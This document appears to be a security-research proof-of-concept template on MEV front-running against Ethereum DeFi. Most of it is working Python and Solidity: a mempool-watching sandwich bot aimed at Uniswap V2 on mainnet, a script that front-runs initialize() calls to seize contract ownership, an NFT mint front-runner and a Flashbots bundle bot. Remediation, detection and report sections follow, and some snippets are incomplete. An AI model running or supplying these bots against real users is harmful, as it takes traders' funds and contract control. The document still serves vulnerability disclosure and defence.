# MEV Front-Running Attack PoC Template

## Vulnerability Overview

**Vulnerability Type:** MEV (Maximal Extractable Value) Front-Running  
**Severity:** Critical  
**CVSS 3.1 Score:** 9.1 (Critical)  
**CVSS Vector:** CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H  
**SWC:** SWC-114 (Transaction Order Dependence)  
**CWE:** CWE-362 (Concurrent Execution using Shared Resource with Improper Synchronization)

## Description

MEV front-running occurs when an attacker monitors the mempool for pending transactions and submits their own transaction with a higher gas price to execute before the victim's transaction. This is particularly profitable in DEX trades, NFT mints, and DeFi protocols.

## Attack Vectors

### 1. DEX Front-Running (Sandwich Attack)

**Victim Transaction:**
```solidity
// User wants to swap 10 ETH for TOKEN
swapExactETHForTokens{value: 10 ether}(
    amountOutMin: 1000 * 10**18,
    path: [WETH, TOKEN],
    to: msg.sender,
    deadline: block.timestamp + 300
)
```

**Attacker Strategy:**
```
1. Detect victim's swap in mempool
2. Front-run: Buy TOKEN (raises price)
3. Victim's trade executes at worse price
4. Back-run: Sell TOKEN (profit from price increase)
```

**PoC Script:**
```python
from web3 import Web3
import json
import time

w3 = Web3(Web3.WebsocketProvider('wss://eth-mainnet.g.alchemy.com/v2/YOUR_KEY'))

# DEX Router contract
router_address = '0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D'  # Uniswap V2
router_abi = json.load(open('uniswap_router_abi.json'))
router = w3.eth.contract(address=router_address, abi=router_abi)

# Attacker wallet
attacker_address = '0xYOUR_ADDRESS'
private_key = 'YOUR_PRIVATE_KEY'

def detect_large_swap(tx):
    """Detect profitable swap transactions"""
    
    # Decode input data
    if tx['to'] == router_address:
        try:
            func, params = router.decode_function_input(tx['input'])
            
            # Check if it's swapExactETHForTokens
            if func.fn_name == 'swapExactETHForTokens':
                eth_amount = w3.from_wei(tx['value'], 'ether')
                
                # Only front-run large swaps (>5 ETH)
                if eth_amount > 5:
                    print(f"[!] Large swap detected: {eth_amount} ETH")
                    return True, params
        except:
            pass
    
    return False, None

def execute_sandwich_attack(victim_tx, params):
    """Execute sandwich attack"""
    
    victim_gas_price = victim_tx['gasPrice']
    path = params['path']
    token_address = path[1]
    
    # Step 1: Front-run - Buy token
    front_run_amount = w3.to_wei(1, 'ether')  # Use 1 ETH
    front_run_gas = victim_gas_price + w3.to_wei(10, 'gwei')  # +10 gwei
    
    front_run_tx = router.functions.swapExactETHForTokens(
        0,  # amountOutMin (accept any amount for speed)
        path,
        attacker_address,
        int(time.time()) + 300
    ).build_transaction({
        'from': attacker_address,
        'value': front_run_amount,
        'gas': 200000,
        'gasPrice': front_run_gas,
        'nonce': w3.eth.get_transaction_count(attacker_address)
    })
    
    signed_front = w3.eth.account.sign_transaction(front_run_tx, private_key)
    front_run_hash = w3.eth.send_raw_transaction(signed_front.rawTransaction)
    
    print(f"[+] Front-run TX: {front_run_hash.hex()}")
    
    # Wait for victim transaction to be mined
    time.sleep(3)  # Adjust based on block time
    
    # Step 2: Back-run - Sell token
    token = w3.eth.contract(address=token_address, abi=ERC20_ABI)
    token_balance = token.functions.balanceOf(attacker_address).call()
    
    # Approve router to spend tokens
    approve_tx = token.functions.approve(router_address, token_balance).build_transaction({
        'from': attacker_address,
        'gas': 50000,
        'gasPrice': front_run_gas,
        'nonce': w3.eth.get_transaction_count(attacker_address)
    })
    
    signed_approve = w3.eth.account.sign_transaction(approve_tx, private_key)
    w3.eth.send_raw_transaction(signed_approve.rawTransaction)
    
    # Sell tokens back for ETH
    back_run_tx = router.functions.swapExactTokensForETH(
        token_balance,
        0,
        [token_address, path[0]],  # TOKEN -> WETH
        attacker_address,
        int(time.time()) + 300
    ).build_transaction({
        'from': attacker_address,
        'gas': 200000,
        'gasPrice': front_run_gas,
        'nonce': w3.eth.get_transaction_count(attacker_address)
    })
    
    signed_back = w3.eth.account.sign_transaction(back_run_tx, private_key)
    back_run_hash = w3.eth.send_raw_transaction(signed_back.rawTransaction)
    
    print(f"[+] Back-run TX: {back_run_hash.hex()}")
    
    # Calculate profit
    print(f"[+] Sandwich attack complete. Check profit.")

# Monitor mempool
def monitor_mempool():
    """Monitor pending transactions"""
    
    def handle_pending_tx(tx_hash):
        tx = w3.eth.get_transaction(tx_hash)
        
        is_target, params = detect_large_swap(tx)
        if is_target:
            execute_sandwich_attack(tx, params)
    
    # Subscribe to pending transactions
    pending_filter = w3.eth.filter('pending')
    
    while True:
        for tx_hash in pending_filter.get_new_entries():
            handle_pending_tx(tx_hash)
        time.sleep(0.1)

# Start monitoring
monitor_mempool()
```

### 2. Initialize() Function Front-Running

**Vulnerable Contract:**
```solidity
// VULNERABLE: Public initialize function
contract MyToken {
    address public owner;
    bool public initialized;
    
    function initialize(address _owner) public {
        require(!initialized, "Already initialized");
        owner = _owner;
        initialized = true;
    }
}
```

**Attack:**
```python
from web3 import Web3

w3 = Web3(Web3.HTTPProvider('https://eth-mainnet.g.alchemy.com/v2/YOUR_KEY'))

# Detect contract deployment
def detect_deployment(tx):
    """Monitor for new contract deployments"""
    
    if tx['to'] is None:  # Contract creation
        print(f"[!] Contract deployment detected: {tx['hash'].hex()}")
        
        # Wait for deployment
        receipt = w3.eth.wait_for_transaction_receipt(tx['hash'])
        contract_address = receipt['contractAddress']
        
        # Immediately call initialize()
        front_run_initialize(contract_address, tx)

def front_run_initialize(contract_address, deployment_tx):
    """Front-run initialize() call"""
    
    # Create contract instance
    contract = w3.eth.contract(
        address=contract_address,
        abi=[{
            "inputs": [{"name": "_owner", "type": "address"}],
            "name": "initialize",
            "outputs": [],
            "stateMutability": "nonpayable",
            "type": "function"
        }]
    )
    
    # Call initialize with attacker address
    init_tx = contract.functions.initialize(ATTACKER_ADDRESS).build_transaction({
        'from': ATTACKER_ADDRESS,
        'gas': 100000,
        'gasPrice': deployment_tx['gasPrice'] + w3.to_wei(50, 'gwei'),  # Higher gas
        'nonce': w3.eth.get_transaction_count(ATTACKER_ADDRESS)
    })
    
    signed = w3.eth.account.sign_transaction(init_tx, PRIVATE_KEY)
    tx_hash = w3.eth.send_raw_transaction(signed.rawTransaction)
    
    print(f"[+] Front-run initialize: {tx_hash.hex()}")
    print(f"[+] Contract ownership stolen!")

# Monitor for deployments
pending_filter = w3.eth.filter('pending')

while True:
    for tx_hash in pending_filter.get_new_entries():
        tx = w3.eth.get_transaction(tx_hash)
        detect_deployment(tx)
```

### 3. Oracle Price Manipulation + Front-Running

**Vulnerable Pattern:**
```solidity
contract PriceFeed {
    uint256 public price;
    
    // VULNERABLE: Price update in same transaction
    function updatePrice() external {
        price = getExternalPrice();  // Fetch from DEX
    }
    
    function buyWithOraclePrice() external payable {
        uint256 currentPrice = price;  // Use stored price
        // ... execute trade
    }
}
```

**Attack:**
```solidity
contract OracleAttack {
    PriceFeed target;
    IUniswapV2Pair pair;
    
    function attack() external {
        // 1. Take flash loan
        uint256 loanAmount = 1000 ether;
        
        // 2. Manipulate DEX price
        pair.swap(loanAmount, 0, address(this), "");
        
        // 3. Trigger oracle update (front-run victim)
        target.updatePrice();
        
        // 4. Victim's transaction executes at manipulated price
        
        // 5. Profit and repay flash loan
    }
}
```

### 4. NFT Mint Front-Running

```python
import requests
from web3 import Web3

w3 = Web3(Web3.WebsocketProvider('wss://eth-mainnet.g.alchemy.com/v2/YOUR_KEY'))

NFT_CONTRACT = '0xNFT_ADDRESS'
NFT_ABI = [...]

nft = w3.eth.contract(address=NFT_CONTRACT, abi=NFT_ABI)

def detect_nft_mint(tx):
    """Detect NFT mint transactions"""
    
    if tx['to'] == NFT_CONTRACT:
        try:
            func, params = nft.decode_function_input(tx['input'])
            
            if func.fn_name in ['mint', 'publicMint']:
                print(f"[!] NFT mint detected!")
                print(f"    Minter: {tx['from']}")
                print(f"    Gas Price: {w3.from_wei(tx['gasPrice'], 'gwei')} gwei")
                
                # Front-run with higher gas
                front_run_nft_mint(tx)
                
                return True
        except:
            pass
    
    return False

def front_run_nft_mint(victim_tx):
    """Front-run NFT mint"""
    
    # Decode victim's parameters
    func, params = nft.decode_function_input(victim_tx['input'])
    
    # Build front-run transaction
    mint_tx = nft.functions.mint(
        quantity=params['quantity']
    ).build_transaction({
        'from': ATTACKER_ADDRESS,
        'value': victim_tx['value'],
        'gas': 300000,
        'gasPrice': victim_tx['gasPrice'] + w3.to_wei(20, 'gwei'),  # +20 gwei
        'nonce': w3.eth.get_transaction_count(ATTACKER_ADDRESS)
    })
    
    signed = w3.eth.account.sign_transaction(mint_tx, PRIVATE_KEY)
    tx_hash = w3.eth.send_raw_transaction(signed.rawTransaction)
    
    print(f"[+] Front-run mint TX: {tx_hash.hex()}")

# Monitor pending transactions
pending_filter = w3.eth.filter('pending')

while True:
    for tx_hash in pending_filter.get_new_entries():
        tx = w3.eth.get_transaction(tx_hash)
        detect_nft_mint(tx)
    time.sleep(0.1)
```

## Advanced MEV Strategies

### 1. Flashbots Bundle

```python
from flashbots import flashbot
from web3 import Web3

w3 = Web3(Web3.HTTPProvider('https://eth-mainnet.g.alchemy.com/v2/YOUR_KEY'))
flashbot(w3, FLASHBOT_SIGNER)

def send_flashbots_bundle(transactions):
    """Send MEV bundle via Flashbots"""
    
    # Bundle: [front-run, victim, back-run]
    bundle = [
        {"signed_transaction": signed_front_run},
        {"hash": victim_tx_hash},  # Victim's transaction
        {"signed_transaction": signed_back_run}
    ]
    
    # Target specific block
    target_block = w3.eth.block_number + 1
    
    # Send bundle
    result = w3.flashbots.send_bundle(
        bundle,
        target_block_number=target_block
    )
    
    print(f"[+] Bundle sent for block {target_block}")
    
    # Wait for inclusion
    bundle_stats = w3.flashbots.get_bundle_stats(
        result.bundle_hash(),
        target_block
    )
    
    if bundle_stats.is_simulated:
        print(f"[+] Bundle simulated successfully")
        print(f"    Expected profit: {bundle_stats.total_profit} wei")

# Monitor and send bundles
def mev_bot():
    """Automated MEV bot"""
    
    pending_filter = w3.eth.filter('pending')
    
    while True:
        for tx_hash in pending_filter.get_new_entries():
            tx = w3.eth.get_transaction(tx_hash)
            
            # Analyze transaction for MEV opportunity
            if is_profitable(tx):
                front_tx, back_tx = create_sandwich(tx)
                send_flashbots_bundle([front_tx, tx, back_tx])
        
        time.sleep(0.1)
```

### 2. Multi-Pool Arbitrage with Front-Running

```python
def find_arbitrage_opportunity(tx):
    """Detect arbitrage opportunities created by large swaps"""
    
    # Simulate victim's swap on Uniswap
    reserves_before = get_reserves(UNISWAP_PAIR)
    simulate_swap(tx, reserves_before)
    reserves_after = get_reserves_after_swap(tx, reserves_before)
    
    # Check Sushiswap price
    sushi_reserves = get_reserves(SUSHISWAP_PAIR)
    
    # Calculate arbitrage profit
    profit = calculate_arb_profit(reserves_after, sushi_reserves)
    
    if profit > PROFIT_THRESHOLD:
        print(f"[!] Arbitrage opportunity: {profit} ETH profit")
        execute_arbitrage(tx, profit)

def execute_arbitrage(victim_tx, expected_profit):
    """Execute cross-DEX arbitrage after front-run"""
    
    # Front-run: Buy on Uniswap (where victim is selling)
    # Victim's trade: Sell large amount
    # Back-run: Sell on Sushiswap (higher price due to victim's impact)
    
    flashloan_amount = 100 * 10**18  # 100 ETH
    
    # Use Flashbots to bundle:
    # 1. Flash loan
    # 2. Front-run buy on Uniswap
    # 3. Victim's sell on Uniswap
    # 4. Arbitrage sell on Sushiswap
    # 5. Repay flash loan
    # 6. Profit!
```

## Impact Assessment

**Financial Impact:**
- Victims receive worse prices (slippage)
- Sandwich attacks can extract 1-5% of trade value
- Large trades can lose $10,000+ to MEV
- NFT mints can be completely front-run

**Network Impact:**
- Gas price wars
- Network congestion
- Failed transactions (wasted gas)

**Severity Factors:**
- ✅ DEX with high volume: Critical
- ✅ No slippage protection: High
- ✅ Unprotected initialize(): Critical
- ✅ Oracle manipulation possible: Critical

## Remediation

### 1. Use Commit-Reveal Scheme

```solidity
contract ProtectedSwap {
    mapping(bytes32 => bool) public commitments;
    
    // Step 1: Commit (hide parameters)
    function commit(bytes32 _commitment) external {
        commitments[_commitment] = true;
    }
    
    // Step 2: Reveal (after delay)
    function reveal(
        uint256 amountIn,
        uint256 minAmountOut,
        bytes32 salt
    ) external {
        // Verify commitment
        bytes32 commitment = keccak256(abi.encode(
            msg.sender, amountIn, minAmountOut, salt
        ));
        
        require(commitments[commitment], "No commitment");
        
        // Execute swap
        _executeSwap(amountIn, minAmountOut);
    }
}
```

### 2. Use Flashbots Protect RPC

```javascript
// Frontend: Use Flashbots Protect RPC
const provider = new ethers.providers.JsonRpcProvider(
  'https://rpc.flashbots.net'  // Private mempool
);

// Transactions sent here are private (not visible in public mempool)
const tx = await contract.swap(amount, {
  // ... transaction params
});

// No front-running possible!
```

### 3. Implement Slippage Protection

```solidity
function swapWithProtection(
    uint256 amountIn,
    uint256 minAmountOut,  // CRITICAL: Set realistic minimum
    address[] calldata path
) external {
    uint256 amountOut = _executeSwap(amountIn, path);
    
    require(amountOut >= minAmountOut, "Slippage too high");
}
```

### 4. Use Access Control on Initialize

```solidity
contract SecureInitialize {
    address public owner;
    bool public initialized;
    address private immutable deployer;
    
    constructor() {
        deployer = msg.sender;
    }
    
    function initialize(address _owner) external {
        require(!initialized, "Already initialized");
        require(msg.sender == deployer, "Only deployer");  // CRITICAL
        
        owner = _owner;
        initialized = true;
    }
}
```

### 5. Use Time-Weighted Average Price (TWAP)

```solidity
contract TWAPOracle {
    struct Observation {
        uint256 timestamp;
        uint256 price;
    }
    
    Observation[] public observations;
    
    function getTWAP(uint256 duration) public view returns (uint256) {
        uint256 endTime = block.timestamp;
        uint256 startTime = endTime - duration;
        
        // Calculate time-weighted average
        // Resistant to single-block manipulation
    }
}
```

## Detection and Monitoring

```python
# Detect if you've been sandwich attacked
def detect_sandwich_attack(tx_hash):
    """Analyze transaction for sandwich attack"""
    
    receipt = w3.eth.get_transaction_receipt(tx_hash)
    block = w3.eth.get_block(receipt['blockNumber'], full_transactions=True)
    
    # Find your transaction index
    your_tx_index = receipt['transactionIndex']
    
    # Check previous transaction (front-run?)
    if your_tx_index > 0:
        prev_tx = block['transactions'][your_tx_index - 1]
        if is_same_pair_trade(prev_tx, tx_hash):
            print(f"[!] FRONT-RUN DETECTED: {prev_tx['hash'].hex()}")
    
    # Check next transaction (back-run?)
    if your_tx_index < len(block['transactions']) - 1:
        next_tx = block['transactions'][your_tx_index + 1]
        if is_same_pair_trade(next_tx, tx_hash):
            print(f"[!] BACK-RUN DETECTED: {next_tx['hash'].hex()}")
    
    # If both detected = sandwich attack
```

## References

- **Flashbots:** https://docs.flashbots.net/
- **MEV Research:** https://www.mev.wiki/
- **SWC-114:** https://swcregistry.io/docs/SWC-114
- **Sandwich Attack Analysis:** https://eigenphi.io/

## Report Template

```markdown
**Title:** MEV Front-Running Vulnerability in DEX Swap Function

**Severity:** Critical (CVSS 9.1)

**Contract:** 0xCONTRACT_ADDRESS

**Description:**
The swap function is vulnerable to MEV front-running attacks (sandwich attacks).
Large swaps can be detected in the mempool and exploited for profit.

**Impact:**
- Users receive worse prices
- 1-5% of trade value extracted
- $10,000+ losses on large trades

**Proof of Concept:**
[Include Python script showing sandwich attack detection and execution]

**Remediation:**
1. Implement commit-reveal scheme
2. Recommend Flashbots Protect RPC to users
3. Enforce realistic slippage limits
4. Use TWAP oracles instead of spot prices
```

---

**Template Version:** 1.0  
**Last Updated:** 2025-01-XX  
**Author:** Glasseye Security Research
